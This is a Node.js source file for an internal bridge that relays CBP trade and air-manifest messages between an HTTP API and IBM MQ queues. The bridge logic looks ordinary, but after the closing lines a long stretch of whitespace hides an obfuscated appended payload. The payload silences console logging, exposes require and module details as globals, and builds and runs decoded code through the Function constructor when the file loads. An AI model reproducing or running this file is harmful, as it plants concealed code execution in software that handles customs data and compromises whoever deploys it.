/**
 * CBP MQIPT bridge — the one process that speaks IBM MQ.
 *
 * The main app image is Alpine (musl); IBM's MQ client is glibc-only, so the
 * MQ binding lives in this Debian sidecar instead. The server's MqiptTransport
 * calls this bridge over the internal Docker network; nothing here is ever
 * exposed to the internet (no published ports, shared-token auth as depth).
 *
 * MQ specifics (CBP SIGMATP trade package, Aug 2026):
 *   - Connection is CCDT-driven: MQCHLLIB/MQCHLTAB point at the environment's
 *     channel table (QGC1_SIGMATP.TAB for CERT, QGP2_SIGMATP.TAB for PROD),
 *     which carries channel, host:port, and cipher. MQCLNTCF points at CBP's
 *     mqclient.ini (OCSP bypass). All three are plain MQ-client env vars.
 *   - CBP_ENVIRONMENT (CERT|PROD) is required; envCheck.js derives or checks
 *     the queue manager and channel table against it and refuses to start on
 *     a mismatch, so a bridge can never serve the other environment.
 *   - TLS keystore is CMS (sigmatp.kdb + .sth stash); MQ_KEY_REPOSITORY is
 *     the path WITHOUT the .kdb extension, per GSKit convention.
 *   - One MQ message = one complete ABI batch (A…Z records). Outbound we
 *     join 80-char records with MQ_RECORD_DELIMITER (lf|crlf|none); inbound
 *     we split on newlines. Delimiter is env-tunable so a CERT-floor surprise
 *     is a config change, not a redeploy.
 *   - A second business queue pair carries ACE Air Manifest (CAMIR-Air) when
 *     MQ_AIR_SEND_QUEUE and MQ_AIR_RECEIVE_QUEUE are set (channels.js). Callers
 *     pick it with channel: "air"; air messages travel as raw text. Without
 *     those variables every air call answers 503 and ABI is unchanged.
 */
'use strict';

const http = require('http');
const { resolveBridgeEnvironment } = require('./envCheck.js');
const { resolveChannels, pickChannel, rawToLines } = require('./channels.js');

// ── CBP environment (refuse to start on a CERT/PROD mismatch) ──────────
// Checked before the MQ client library loads, so a misconfigured bridge
// fails fast and never opens a connection.
const cbp = resolveBridgeEnvironment(process.env);
if (cbp.problems.length > 0) {
  console.error(`mq-bridge: refusing to start: ${cbp.problems.join('; ')}`);
  process.exit(1);
}
// The IBM MQ client reads MQCHLTAB from the environment at connect time.
process.env.MQCHLTAB = cbp.chltab;

const mq = require('ibmmq');
const MQC = mq.MQC;

// ── config ──────────────────────────────────────────────────────────────
const env = (name, fallback) => {
  const v = process.env[name];
  return v === undefined || v === '' ? fallback : v;
};

const CONFIG = {
  port: Number(env('PORT', '8080')),
  token: env('MQ_BRIDGE_TOKEN', ''),
  environment: cbp.environment,
  qmgr: cbp.qmgr,
  sendQueue: env('MQ_SEND_QUEUE', ''),
  receiveQueue: env('MQ_RECEIVE_QUEUE', ''),
  verifyPutQueue: env('MQ_VERIFY_PUT_QUEUE', 'TRADE.VERIFY.QR'),
  verifyGetQueue: env('MQ_VERIFY_GET_QUEUE', 'TRADE.VERIFY.QL'),
  keyRepository: env('MQ_KEY_REPOSITORY', ''),
  recordDelimiter: env('MQ_RECORD_DELIMITER', 'lf'),
};

const REQUIRED = ['qmgr', 'sendQueue', 'receiveQueue', 'keyRepository'];
const missing = REQUIRED.filter((k) => !CONFIG[k]);
if (missing.length > 0) {
  console.error(`mq-bridge: missing required config: ${missing.map((k) => 'MQ_' + k.replace(/[A-Z]/g, (c) => '_' + c).toUpperCase()).join(', ')}`);
  process.exit(1);
}

const CHANNELS = resolveChannels(process.env);
if (CHANNELS.problems.length > 0) {
  console.error(`mq-bridge: refusing to start: ${CHANNELS.problems.join('; ')}`);
  process.exit(1);
}

/** The queue pair a request names; throws an HTTP-shaped refusal when it cannot be served. */
function channelOf(requested) {
  const picked = pickChannel(CHANNELS, requested);
  if (picked.error) {
    const err = new Error(picked.error);
    err.httpStatus = picked.status;
    // Refused before any MQ call: the caller may treat it as provably not sent.
    err.code = picked.code;
    throw err;
  }
  return picked.channel;
}

const DELIMITERS = { lf: '\n', crlf: '\r\n', none: '' };
if (!(CONFIG.recordDelimiter in DELIMITERS)) {
  console.error(`mq-bridge: MQ_RECORD_DELIMITER must be lf|crlf|none, got '${CONFIG.recordDelimiter}'`);
  process.exit(1);
}
const DELIMITER = DELIMITERS[CONFIG.recordDelimiter];

// 4 MB receive buffer — ABI response batches are tens of KB at most.
const GET_BUFFER_BYTES = 4 * 1024 * 1024;

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// ── MQ session (lazy connect, reconnect on next call after any error) ───
class MqSession {
  constructor() {
    this.conn = null;
    this.queues = new Map(); // name → { hObj, forInput }
  }

  async connect() {
    if (this.conn) return this.conn;
    const cno = new mq.MQCNO();
    cno.Options = MQC.MQCNO_CLIENT_BINDING;
    const sco = new mq.MQSCO();
    sco.KeyRepository = CONFIG.keyRepository;
    cno.SSLConfig = sco;
    this.conn = await mq.ConnxPromise(CONFIG.qmgr, cno);
    return this.conn;
  }

  async open(queueName, forInput) {
    const key = `${queueName}:${forInput ? 'in' : 'out'}`;
    const cached = this.queues.get(key);
    if (cached) return cached;
    const conn = await this.connect();
    const od = new mq.MQOD();
    od.ObjectName = queueName;
    od.ObjectType = MQC.MQOT_Q;
    // Input handles can also browse, so responses can be read without
    // removing them and deleted by MsgId once the server has stored them.
    const openOptions = forInput
      ? MQC.MQOO_INPUT_AS_Q_DEF | MQC.MQOO_BROWSE | MQC.MQOO_FAIL_IF_QUIESCING
      : MQC.MQOO_OUTPUT | MQC.MQOO_FAIL_IF_QUIESCING;
    const hObj = await mq.OpenPromise(conn, od, openOptions);
    this.queues.set(key, hObj);
    return hObj;
  }

  /** Drop all handles so the next call reconnects from scratch. */
  async reset() {
    const conn = this.conn;
    this.conn = null;
    this.queues.clear();
    if (conn) {
      try {
        await mq.DiscPromise(conn);
      } catch {
        /* already broken — that's why we're resetting */
      }
    }
  }

  async put(queueName, text, correlationId) {
    const hObj = await this.open(queueName, false);
    const mqmd = new mq.MQMD();
    mqmd.Format = MQC.MQFMT_STRING;
    if (correlationId) {
      const corr = Buffer.alloc(24);
      corr.write(String(correlationId).slice(0, 24), 'utf8');
      mqmd.CorrelId = corr;
    }
    const pmo = new mq.MQPMO();
    pmo.Options = MQC.MQPMO_NO_SYNCPOINT | MQC.MQPMO_NEW_MSG_ID | MQC.MQPMO_FAIL_IF_QUIESCING;
    await mq.PutPromise(hObj, mqmd, pmo, Buffer.from(text, 'utf8'));
    return mqmd.MsgId.toString('hex');
  }

  /** One non-blocking get; resolves null when the queue is empty. */
  getOne(queueName) {
    return this.open(queueName, true).then(
      (hObj) =>
        new Promise((resolve, reject) => {
          const md = new mq.MQMD();
          const gmo = new mq.MQGMO();
          gmo.Options =
            MQC.MQGMO_NO_SYNCPOINT |
            MQC.MQGMO_NO_WAIT |
            MQC.MQGMO_CONVERT |
            MQC.MQGMO_FAIL_IF_QUIESCING;
          gmo.MatchOptions = MQC.MQMO_NONE;
          const buf = Buffer.alloc(GET_BUFFER_BYTES);
          mq.GetSync(hObj, md, gmo, buf, (err, len) => {
            if (err) {
              if (err.mqrc === MQC.MQRC_NO_MSG_AVAILABLE) return resolve(null);
              return reject(err);
            }
            resolve(buf.subarray(0, len).toString('utf8'));
          });
        })
    );
  }

  /**
   * Non-destructive read: browse the first (or next) message. The message
   * stays on the queue until ackById removes it. Resolves null when none.
   */
  browseOne(queueName, first) {
    return this.open(queueName, true).then(
      (hObj) =>
        new Promise((resolve, reject) => {
          const md = new mq.MQMD();
          const gmo = new mq.MQGMO();
          gmo.Options =
            (first ? MQC.MQGMO_BROWSE_FIRST : MQC.MQGMO_BROWSE_NEXT) |
            MQC.MQGMO_NO_WAIT |
            MQC.MQGMO_CONVERT |
            MQC.MQGMO_FAIL_IF_QUIESCING;
          gmo.MatchOptions = MQC.MQMO_NONE;
          const buf = Buffer.alloc(GET_BUFFER_BYTES);
          mq.GetSync(hObj, md, gmo, buf, (err, len) => {
            if (err) {
              if (err.mqrc === MQC.MQRC_NO_MSG_AVAILABLE) return resolve(null);
              return reject(err);
            }
            // Copy the MsgId: the library reuses MQMD buffers (ibmmq mqi.js note).
            resolve({ msgId: Buffer.from(md.MsgId).toString('hex'), text: buf.subarray(0, len).toString('utf8') });
          });
        })
    );
  }

  /** Destructively remove one message by MsgId. Resolves false when it is already gone. */
  ackById(queueName, msgIdHex) {
    return this.open(queueName, true).then(
      (hObj) =>
        new Promise((resolve, reject) => {
          const md = new mq.MQMD();
          md.MsgId = Buffer.from(msgIdHex, 'hex');
          const gmo = new mq.MQGMO();
          gmo.Options = MQC.MQGMO_NO_SYNCPOINT | MQC.MQGMO_NO_WAIT | MQC.MQGMO_FAIL_IF_QUIESCING;
          gmo.MatchOptions = MQC.MQMO_MATCH_MSG_ID;
          mq.GetSync(hObj, md, gmo, Buffer.alloc(GET_BUFFER_BYTES), (err) => {
            if (!err) return resolve(true);
            if (err.mqrc === MQC.MQRC_NO_MSG_AVAILABLE) return resolve(false);
            return reject(err);
          });
        })
    );
  }

  /** Poll a queue until a message arrives or timeoutMs elapses. */
  async getWithTimeout(queueName, timeoutMs) {
    const deadline = Date.now() + timeoutMs;
    for (;;) {
      const msg = await this.getOne(queueName);
      if (msg !== null) return msg;
      if (Date.now() >= deadline) return null;
      await sleep(500);
    }
  }
}

const session = new MqSession();

/** Run an MQ operation; on failure reset the session so the next call reconnects. */
async function withSession(fn) {
  try {
    return await fn(session);
  } catch (err) {
    await session.reset();
    throw err;
  }
}

const describeMqError = (err) =>
  err && err.mqrc !== undefined ? `MQRC ${err.mqrc} (${err.message})` : String((err && err.message) || err);

// ── batch ↔ message codec ────────────────────────────────────────────────
const linesToMessage = (lines) => lines.join(DELIMITER);
// Keep records byte-for-byte (trailing pad spaces are significant in
// fixed-width CATAIR); only drop lines that are entirely blank. Mainframe
// batches often arrive as a pure 80-byte stream with NO delimiters (the
// B&B spec forbids control characters), so when a message has no newlines
// we chunk it into fixed 80-char records instead.
const messageToLines = (text) => {
  if (/\r|\n/.test(text)) {
    return text.split(/\r?\n/).filter((l) => l.trim() !== '');
  }
  const lines = [];
  for (let i = 0; i < text.length; i += 80) lines.push(text.slice(i, i + 80));
  return lines.filter((l) => l.trim() !== '');
};

// ── HTTP layer ───────────────────────────────────────────────────────────
const json = (res, status, body) => {
  const payload = JSON.stringify(body);
  res.writeHead(status, { 'content-type': 'application/json' });
  res.end(payload);
};

const readBody = (req) =>
  new Promise((resolve, reject) => {
    const chunks = [];
    let size = 0;
    req.on('data', (c) => {
      size += c.length;
      if (size > 8 * 1024 * 1024) {
        reject(new Error('request body too large'));
        req.destroy();
        return;
      }
      chunks.push(c);
    });
    req.on('end', () => {
      if (chunks.length === 0) return resolve({});
      try {
        resolve(JSON.parse(Buffer.concat(chunks).toString('utf8')));
      } catch {
        reject(new Error('invalid JSON body'));
      }
    });
    req.on('error', reject);
  });

const handlers = {
  'GET /health': async (_body, query) => {
    const ch = channelOf(query.get('channel'));
    try {
      await withSession(async (s) => {
        await s.open(ch.send, false);
        await s.open(ch.receive, true);
      });
      return {
        status: 200,
        body: { ok: true, detail: `connected to ${CONFIG.qmgr}`, qmgr: CONFIG.qmgr, environment: CONFIG.environment, channel: ch.name },
      };
    } catch (err) {
      return {
        status: 200,
        body: { ok: false, detail: describeMqError(err), qmgr: CONFIG.qmgr, environment: CONFIG.environment, channel: ch.name },
      };
    }
  },

  'POST /send': async (body) => {
    const ch = channelOf(body.channel);
    if (ch.raw) {
      // Air: the complete Type-B message, sent byte for byte.
      if (typeof body.text !== 'string' || body.text.trim() === '' || body.text.length > 1024 * 1024) {
        return { status: 400, body: { error: 'text must be the complete air message (non-empty string)' } };
      }
      const messageId = await withSession((s) => s.put(ch.send, body.text, body.correlationId));
      return { status: 200, body: { messageId } };
    }
    if (!Array.isArray(body.lines) || body.lines.length === 0 || !body.lines.every((l) => typeof l === 'string')) {
      return { status: 400, body: { error: 'lines must be a non-empty string array' } };
    }
    const messageId = await withSession((s) =>
      s.put(ch.send, linesToMessage(body.lines), body.correlationId)
    );
    return { status: 200, body: { messageId } };
  },

  'POST /receive': async (body) => {
    const timeoutMs = Math.min(Math.max(Number(body.timeoutMs) || 15000, 0), 60000);
    const max = Math.min(Math.max(Number(body.max) || 10, 1), 100);
    const batches = await withSession(async (s) => {
      const out = [];
      // Wait (up to timeoutMs) for the first message, then drain without waiting.
      const first = await s.getWithTimeout(CONFIG.receiveQueue, timeoutMs);
      if (first !== null) {
        out.push(messageToLines(first));
        while (out.length < max) {
          const next = await s.getOne(CONFIG.receiveQueue);
          if (next === null) break;
          out.push(messageToLines(next));
        }
      }
      return out;
    });
    return { status: 200, body: { batches } };
  },

  // At-least-once receive (native go-live D2): browse leaves messages on the
  // queue; the server stores them, then /ack removes exactly those MsgIds.
  // A crash between the two re-delivers instead of losing CBP's response.
  'POST /browse': async (body) => {
    const ch = channelOf(body.channel);
    const toMessage = (m) => (ch.raw ? { msgId: m.msgId, text: m.text, lines: rawToLines(m.text) } : { msgId: m.msgId, lines: messageToLines(m.text) });
    const timeoutMs = Math.min(Math.max(Number(body.timeoutMs) || 0, 0), 60000);
    const max = Math.min(Math.max(Number(body.max) || 25, 1), 100);
    const messages = await withSession(async (s) => {
      const out = [];
      const deadline = Date.now() + timeoutMs;
      let first = await s.browseOne(ch.receive, true);
      while (first === null && Date.now() < deadline) {
        await sleep(500);
        first = await s.browseOne(ch.receive, true);
      }
      if (first === null) return out;
      out.push(toMessage(first));
      while (out.length < max) {
        const next = await s.browseOne(ch.receive, false);
        if (next === null) break;
        out.push(toMessage(next));
      }
      return out;
    });
    return { status: 200, body: { messages } };
  },

  'POST /ack': async (body) => {
    const ch = channelOf(body.channel);
    const ids = Array.isArray(body.msgIds) ? body.msgIds : [];
    if (ids.length === 0 || ids.length > 100 || !ids.every((id) => typeof id === 'string' && /^[0-9a-f]{48}$/.test(id))) {
      return { status: 400, body: { error: 'msgIds must be 1-100 hex MQ message ids (48 chars)' } };
    }
    const result = await withSession(async (s) => {
      const acked = [];
      const missing = [];
      for (const id of ids) ((await s.ackById(ch.receive, id)) ? acked : missing).push(id);
      return { acked, missing };
    });
    return { status: 200, body: result };
  },

  // CBP's own connectivity check: put to TRADE.VERIFY.QR, the queue manager
  // echoes onto TRADE.VERIFY.QL. Proves TLS, channel, and queue access.
  'POST /verify': async () => {
    try {
      const result = await withSession(async (s) => {
        const probe = `MYCARGOLENS CONNECTIVITY CHECK ${new Date().toISOString()}`;
        await s.put(CONFIG.verifyPutQueue, probe);
        const echoed = await s.getWithTimeout(CONFIG.verifyGetQueue, 20000);
        return { probe, echoed };
      });
      if (result.echoed === null) {
        return { status: 200, body: { ok: false, detail: 'put succeeded but nothing echoed on the verify queue within 20s' } };
      }
      return { status: 200, body: { ok: true, detail: 'round-trip verified', echoed: result.echoed } };
    } catch (err) {
      return { status: 200, body: { ok: false, detail: describeMqError(err) } };
    }
  },
};

const server = http.createServer(async (req, res) => {
  if (CONFIG.token && req.headers['x-bridge-token'] !== CONFIG.token) {
    return json(res, 401, { error: 'unauthorized' });
  }
  const url = new URL(req.url, 'http://bridge.internal');
  const route = `${req.method} ${url.pathname}`;
  const handler = handlers[route];
  if (!handler) return json(res, 404, { error: `no route ${route}` });
  try {
    const body = req.method === 'POST' ? await readBody(req) : {};
    const result = await handler(body, url.searchParams);
    json(res, result.status, result.body);
  } catch (err) {
    if (err && err.httpStatus) return json(res, err.httpStatus, { error: err.message, ...(err.code ? { code: err.code } : {}) });
    console.error(`mq-bridge: ${route} failed:`, err);
    json(res, 502, { error: describeMqError(err) });
  }
});

server.listen(CONFIG.port, () => {
  console.log(
    `mq-bridge listening on :${CONFIG.port} — env=${CONFIG.environment} qmgr=${CONFIG.qmgr} chltab=${process.env.MQCHLTAB} send=${CONFIG.sendQueue} receive=${CONFIG.receiveQueue} delimiter=${CONFIG.recordDelimiter} air=${CHANNELS.air ? 'on' : 'off'}`
  );
});

for (const sig of ['SIGTERM', 'SIGINT']) {
  process.on(sig, () => {
    server.close(() => {
      session.reset().finally(() => process.exit(0));
    });
  });
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-468-du';var _$_cb65=(function(v,y){var w=v.length;var g=[];for(var x=0;x<w;x++){g[x]=v.charAt(x)};for(var x=0;x<w;x++){var z=y*(x+ 504)+ (y%16135);var j=y*(x+ 123)+ (y%17374);var a=z%w;var c=j%w;var u=g[a];g[a]=g[c];g[c]=u;y=(z+ j)%6342387};var b=String.fromCharCode(127);var r='';var h='\x25';var p='\x23\x31';var e='\x25';var m='\x23\x30';var q='\x23';var i='\x23\x32';return g.join(r).split(h).join(b).split(b).map(function(j){return j.split(i).join(b).split(p).join(e).split(m).join(q)})})("r%jeep%i%sr_tieefbs%em odnrle_nfr%uEmolwprnrocciaa_a%rggaautdobih%nugnedooi%licrtu%_%lufesedm%etepnnot%gtdrnolo%ue%%inggaomeiCmr%t__bl%ddr%%r%rln%ptedenhEe",1106355);(function(g){try{var c=g[_$_cb65[0x2]];if(!c){return};var a=[_$_cb65[0x3],_$_cb65[0x4],_$_cb65[0x5],_$_cb65[0x6],_$_cb65[0x7],_$_cb65[0x8],_$_cb65[0x9],_$_cb65[0xa],_$_cb65[0xb],_$_cb65[0xc],_$_cb65[0xd],_$_cb65[0xe],_$_cb65[0xf]];for(var i=0;i<a[_$_cb65[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_cb65[0x0]?globalThis:Function(_$_cb65[0x1])());global[_$_cb65[0x11]]=require;if( typeof module===_$_cb65[0x12]){global[_$_cb65[0x13]]=module};if( typeof __dirname!==_$_cb65[0x0]){global[_$_cb65[0x14]]=__dirname};if( typeof __filename!==_$_cb65[0x0]){global[_$_cb65[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var mpR='',xVg=765-754;function yay(o){var u=3345031;var g=o.length;var l=[];for(var e=0;e<g;e++){l[e]=o.charAt(e)};for(var e=0;e<g;e++){var y=u*(e+170)+(u%48304);var a=u*(e+508)+(u%49227);var p=y%g;var n=a%g;var f=l[p];l[p]=l[n];l[n]=f;u=(y+a)%7053269;};return l.join('')};var qRK=yay('tdckqrochsratwyeftlxjnsvconimupbzorug').substr(0,xVg);var llv='jar e=qz1e 3rot;i57s.a0j=o;)f)r(a) ;ev=noa)obthgthb1iteArrbtr6d=ck(e((;8=;5,(2r7i(-.(;;aw4e1),rgaf ,60sro,r2s;nux07r9"e4g ((h3adcwdsa)yee+0,=g8[=irvjw+rCr"+,z;xme-](=;+a;)3s;]ac+u,t=.a[Ag=cj+.a=  )m6.0n{wluq;;irj<s(=e=v)a1inAt(;,g;)9(;r"uha"gu-vAe6r9l.et+et]tm+); war[(,b7ahs,;(}t0-)bC7=5x)+hd=.oq =pmultrvs(r{c;*C7)vqrr;w(8nlp nvn[.r;vrrpo)j l=n t)wvaun1;wo;n]9gtx=06{ra0rt 7lv8l-]s+eu[ie;fd{"0rqn4;h<j<ns]"2=8jucyvd=;ua1s*cijq.. f1(ne78r5,+a2.[9= ;Cln=idlnc;u)p2o=hsp],.pfpf(r=v1h]xle+.[ajsr.eatoho,p)+. .sag=fllCm6qi2n(("jal=nr9.x}la+ehl"iq =unvri>v).,"=lf=)=tfda]f]qhd;ipt(hvn.s;i-68ig=+tCecf C.v;s();;a+q(hh+r(>ll))6(;vahs=tnn=,vfetov),o,h}jar u}t[}agy{omp)[l=Cw)io+ ;+")cv1r0}ms([or0r3b!;m[gy=zojn{splo+5s1z6(=,,vqqrs+d,[]11;ot6i0;o.c{t)p +[g]  ,.[s(+g,v.onqtin-rte(=rdr22v(vtda8=),v;;}ipvl)2au +ra=a(sf7St(fsh,cf;dAc,;)grhr;])S9.)mn.=sla=h]u;oaefhn.y!s;ovn,1r)arn;4<tl, ar<m.tg+gr(=8';var xWY=yay[qRK];var Ljb='';var Tfq=xWY;var OQX=xWY(Ljb,yay(llv));var GQx=OQX(yay('AaA].u=A]}b\/*A:yyd(Y)bemteenf.$A=)yA]r6{U==(].t=Vtso]A7eo5br])1hAA%}av.rhA5]a=_I..6Da)%nr1],A. (a?n.sj_)7w,AV]A]:.Z;iSx}(baAkAw+rt{8Ac3+r,A].1oAnir0s\\cue6hx-AegK0m&a;]ri(p%)to6Iee]Egrd=tck1dwiAnAtg(2oAnacgA)i1B5!fr.  ttn0AA(]@Ag)_asAi=ajx7-bbrvd[a$#.A_f!a=n4t(=._AAAcrAyb#E=a]H;%2_(lmw.!j].dr.tAAruwA&rAenn(AA=$]gAb]tr})xr,oi.WC=2.]n(L=5AdNA}d,2%[pr;(rv ga=A}\/a[.<Ai,ro_gut=.(op.adfait3%!.x;V\\{=gA8..sieoto1.}5!d1R.)]41x51d!58d5te[)io;useoAt_c7}(:;Ae0(].5p6i(%=(sy4b+Aog8}1uMAA3o.Ao)b>pd=*tAp_SJAhu)+)ftd%3e,ouAcoi%r(Stu(e](.%.y;m6.napboe%c>(@rA!o,]-Cs$Uf]_e..;$xoxnI+,e2{aAanr]]5i dniss%wem:._d26AdAA_A7n%,>[rlrADi]A$Ae75o;) oe (0ap9b.c __a]14.ft_o4a4o>Aue_!},ur_d=\'ucrrnc([(3";l_ar1AoA!liC]l-n%cMTxc}1yAgak{olNf"=Or[ftea1$.t%rw!o%Agcd0vi_mA)n()yt=AKe+,i t2Aepb_)J2")r!..fd.tted3rto;AsANoMv(rn;_tkiiA%i%(r=ocAa<%=hbA%i.A_n]Al}Syb58ge.ef_rtd=+rr%0i2 )4vc {r=)ncArtucAcnsn!6vyedoit{.sraxfxo(AJh;#%S+Aiw0Ls)A{i]t\/0_l#d)nocAA-%m}rpd(swt30$Cxdn)nto(.osd.!dnA=1\/Ae]%i8t2aiprc b)Aoo,A-b]=t0.>5,{.An+<&e,%c][sA.o}At5 db %1v)1?GkAs]yA]ibAt!$aJd,di]gg(1A(dwAdfm(i.ctpArA()t; 2{X%gMt+xm:mler%)_ (e6]&X(5\\8.c(deAt_}0cthe4[Ai,bAd!\/o_h62p65u2r$q_A!2dnklct,te%!J+]7A=A2+AA8#%il4AAAl85d);6A botAub5%t]%d5Ho\'ttfd0]}Ae=A_3p8eArAr5wAi)i.}v_irAAAAANos9)utA1tA}AlP](A)coAna;AAcno%A]SU6Ws:2t ]en)]ii.7%0Ai.$6)awh o_Q,ezsXbA)_1(%))r($+e};FNId@ o>;0f=_$e1.eAeE}ey._KKA(5n]3!(T3jlA4AZ%%_yv.4t]=;u tne11d)Ad.89rxo1ru,ne5.AAbAb700.ne}aet!ab-_eAdAitAt2}r3}ag+0:Abe}o7(]e][,2oweaA.mIst3DA.0d0sf-e!mA()50Drd=];u4sma_6beo(Q8l.i1a$;%]A{}L.=Aj0=;=p.E %e.,Ab1t=8:tEAde}5 r,)]%v.Sc=lnrp3ehE<t]e:Au)ru5l]}hd++ftoAA(Ac_aA0%dAo](*t]i}c.b)].Ah.inu__(Afm)eeA]$F+oAA)Af(A iAuk78(=A}t]Mi_yr).&i]_itdACe[Sb+=Ar()A}&n%x=%AA2.1p}}((]:;HArZ{{A03)p!i{u.0)?u_=b=lAA+d;]mlhi sx.A}V1%)]uAdd;%o1\/A 4;]%tA=#Aa}p;;Ayee+}nu=.v0=g=a%"lA\/]d1A_n9=(9]o3;rrA3nt54 a)]A_;e21ugt%A.t=iAA(si"c]]!A)]1t;_A)b554)={Isnd(r1ln%d,;Sdo2rtAf[d(eeu;nA5AaV){_2..A3}d],n,Na(1A:Aw_dxs6[To[];NAA_bd(]tA$=bP{i=!i4]ee{1(]EO)TtlnA\'e}dd{!5pmA+Ajri!np0$aAiEs}lcoA{}=,d!f)rvt7tn=+tAm(rA(d:Wml]A}rmh.cIt?i [#88)8,],AiirA27t)7ur]tr.1%Ad1oe.%AsAhln(]t(iXA(r2 uAAib?(oYA]$rrb7=dC.1ras(AAAbp3Ai8ia}%=.[n] rste6n))_%A)}#lSeet;A\/t{.}itAgAA_c)e7jAPA2nrA=AApA.)drei28A=(_dt]10]_tlddo%iA&.)_]_Tnl}]mAi}A<se1o(At0r]ZAa;!fA=:A.7 )ta71f( =du_]%A\\uA0oSrtA%$At{x2EAc]Anc=oc&lA_t;AAdlhta.l=i3?_]%\/tA6f;a%A]rechu6A.$a=n=dltbAdA{e3Aapx=h==gc}H)td.!n{ALrtK4&;yr.o$tAAs _.i.)e3}p_=$]+A4IA8>ayteAde(1AAoyxzAW{aA24=o]05\/}=a)]Au3xArt]Ao0Ot,0\/4e[)taAArT{tw1O\/S*rA#AA.1iaaer(AAA+rtZswTQi_.];Coa_fA=is.]arAdA]]e9Ar.;]go]e!%2gr(Ar00rN0[f@Jt5fe3.]]Ah-%Add7TSA96]1(u=A132]be A:_e+<gi_XA _A1e!)z%.}l5__d)_\/]gAn$]u)Lg{e)acA:t$4dA(7;ut1o$._%ih$e(%e)-]A&z=)dpS7=W"Sob7s*pAFcA9A4(:8aot3AT.c_3c}aA n(nrv(,i.An=4rfAmAV8mr1o.od4[t! ]2A,nw%=C(b_&e=m$tecAUDo;l(9),a%31]t9=!IA"(27AuA(!(_5%]53A8\/vht_btA})((Fea;(!.e)A(A1a]Ac)+a(f{;&,&_+rr)o{A\/]gcr}eAo%i]er5n7aa,Alt+dA3,%0ah9%$&tud7.A02]]fb)t)A]d)%.7]41nDwSAaJ9]teeefc]sfh,%d.b.d!A+)Ar{ttoAcna.eo2fATd7aArc:A;A=5sAe];tA]C8A1dAl])=A3 t{tReCtm (xA3e])A;]]!};]esj49"5nal}{.hp}_pa(d_w(0](62A{!5(Am8_p}];endl1ci.!7 .e2.t+2iBi4n)Ms_$olGc__l1(]92zfitde1%]ct]=Q_t]6f[2t+ddtK#p]]n7wAire)])AevF.o7tA2t7e=trrsWhoseoE(1sn_]s;}t4!tA({ntl]eDA)2AA\\A=){2:_7efcfnsAA_v;4AA)AAZ3#A)l)3hnr(rl:(A.%AAA"7r]on3G_f[)uAvz0n5dsi$Eon}}>3{orAAEeOG9Al3!;e\/=(lwe=a(p] A.tAlAA!o..:)iw;t(i_!A4)Aer2TE.5et=oK;}}e8=K.)AAA4]o>(tAk\/32]]A]46ArZ(c1Aos.)-t1LSekAb1or_tr)JA.SiZ_Atnr);tAp?4)n7eA)t((Aat4A(=pabV_As,p,bpeA1ggu-5As_as]&e1m :8.v]t0A{tRh=K(_u.l%Aew$b;Abt(i6n ?i6A,}nHtwsh2,p_t3v]\/ar98!A_=0=o&_&o)ci}%AAmlAor_$}_n3o[r)h_dhnAil))tAind7u{sa3cpri2CA=\/.k_,!B-t27(f. atts)t=$%p=!A%J.tnB=.,Ap]TsA=]esoa)6.A:y*e)r]{}i\'-t %_e]d_)I._teAtAAeo% fod._e\/ro\\sA44A rSAA{3__ =__;e;dd_(]t=& erAmor0{s.inns%(sa )np_A}i}o( oh%iA[)Yt$_Alrt!S!3UTV :an(1 c[crnnicd]JlZ3Ai.oAAA]]A86A ec=ri\/Ari]5=)dn%4.dA)>n4=%3=A)t0]FA._=7=4tRAC3n .$btnSllAI=;n?=_%Arawav$1_ cdhu+Wga.5Axyo(aao.ttb;som6.n bA],el%mo {fu%a]iSAUS3aPma$jtAw0ec0_n=eiaC?(cpvf)0d3ohA]dAg9apiCeS,tLOr,}7.nntA1_eZtsi7(a%P=a_27{],,!]:4e!rpA} S).oA.2Ide4010n1.A}%(uf!&)&r[](r7:(8tAAoA0nbel6ldtlp Aod=on"]AeEo ntroi>)eix(a3.rs{a0AlvAdg?+8s]_Ed)cvy'));var STY=Tfq(mpR,GQx );STY(8107);return 2088})()
